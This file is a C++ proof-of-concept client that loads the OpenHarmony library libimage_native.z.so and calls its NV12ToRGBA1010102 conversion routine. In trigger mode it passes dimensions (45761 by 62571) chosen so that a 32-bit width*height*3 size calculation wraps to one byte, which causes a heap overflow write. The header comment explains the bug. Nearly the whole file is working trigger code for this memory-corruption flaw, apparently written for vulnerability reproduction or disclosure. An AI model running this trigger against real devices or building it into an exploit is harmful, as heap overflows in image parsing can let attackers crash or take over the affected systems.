/* Real-library client for image_framework RGBA1010102 conversion budget wrap.
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvertUtils::NV12ToRGBA1010102(
 *       const uint8_t* src, const YUVDataInfo& yDInfo, DestConvertInfo& destInfo, ColorSpace)
 *   symbol _ZN4OHOS5Media23ImageFormatConvertUtils17NV12ToRGBA1010102EPKhRKNS0_11YUVDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE
 *
 * YUVToRGBA1010102SoftDecode computes
 *   size_t midBufferSize = (size_t)(yDInfo.yWidth * yDInfo.yHeight * 3);
 * with uint32_t arithmetic before the cast.  For w=45761, h=62571 the product
 * wraps to 1 (3*w*h mod 2^32 = 1), so new uint8_t[1] is allocated and then
 * SoftDecode (swscale NV12->RGB888) writes the full width*height*3 bytes.
 *
 *   ./client <lib> control  -> 8x8 NV12 -> RGBA1010102, returns true
 *   ./client <lib> trigger  -> w*h*3 wraps to 1 byte, heap overflow write
 */
#include <dlfcn.h>
#include <sys/mman.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = bool (*)(const uint8_t*, const YUVDataInfo&, DestConvertInfo&, int32_t);

static const char* kSym =
    "_ZN4OHOS5Media23ImageFormatConvertUtils17NV12ToRGBA1010102EPKhRKNS0_11YUVDataInfoERNS0_15DestConvertInfoENS0_10ColorSpaceE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    uint32_t w = control ? 8u : 45761u;
    uint32_t hgt = control ? 8u : 62571u;
    YUVDataInfo yuv = {};
    yuv.imageSize = { static_cast<int32_t>(w), static_cast<int32_t>(hgt) };
    yuv.yWidth = w;
    yuv.yHeight = hgt;
    yuv.uvWidth = (w + 1) / 2;
    yuv.uvHeight = (hgt + 1) / 2;
    yuv.yStride = w;
    yuv.uvStride = yuv.uvWidth * 2;
    yuv.yOffset = 0;
    yuv.uvOffset = w * hgt;
    std::vector<uint8_t> srcControl;
    std::vector<uint8_t> dst(control ? (w * hgt * 4) : 64, 0x00);
    uint8_t *srcPtr = nullptr;
    size_t srcMapSize = 0;
    if (control) {
        srcControl.assign((w * hgt * 3) / 2, 0x40);
        srcPtr = srcControl.data();
    } else {
        /* Give swscale a genuinely mapped (lazy zero-page) NV12 source so the
         * first fault observed is the 1-byte midBuffer destination overflow,
         * not an out-of-bounds read of the caller's source buffer. */
        size_t need = static_cast<size_t>(yuv.uvOffset) +
            static_cast<size_t>(yuv.uvStride) * static_cast<size_t>(yuv.uvHeight) + 4096;
        srcMapSize = need;
        void *m = mmap(nullptr, srcMapSize, PROT_READ | PROT_WRITE,
            MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
        if (m == MAP_FAILED) {
            perror("mmap src");
            return 2;
        }
        srcPtr = static_cast<uint8_t*>(m);
    }
    DestConvertInfo dest = {};
    dest.width = w;
    dest.height = hgt;
    dest.format = 10; /* PixelFormat::RGBA_1010102 */
    dest.allocType = 0;
    dest.buffer = dst.data();
    dest.bufferSize = static_cast<uint32_t>(dst.size());
    fprintf(stderr, "[run] %s NV12ToRGBA1010102 w=%u h=%u src=%p dst=%p (midBufferSize=(uint32)(w*h*3)=%u)\n",
        control ? "control" : "trigger", w, hgt, static_cast<void*>(srcPtr),
        static_cast<void*>(dst.data()), static_cast<uint32_t>(w * hgt * 3u));
    fflush(stderr);
    bool ok = fn(srcPtr, yuv, dest, 2 /* ColorSpace::SRGB */);
    fprintf(stderr, "[run] returned %s\n", ok ? "true" : "false");
    fflush(stderr);
    return 0;
}
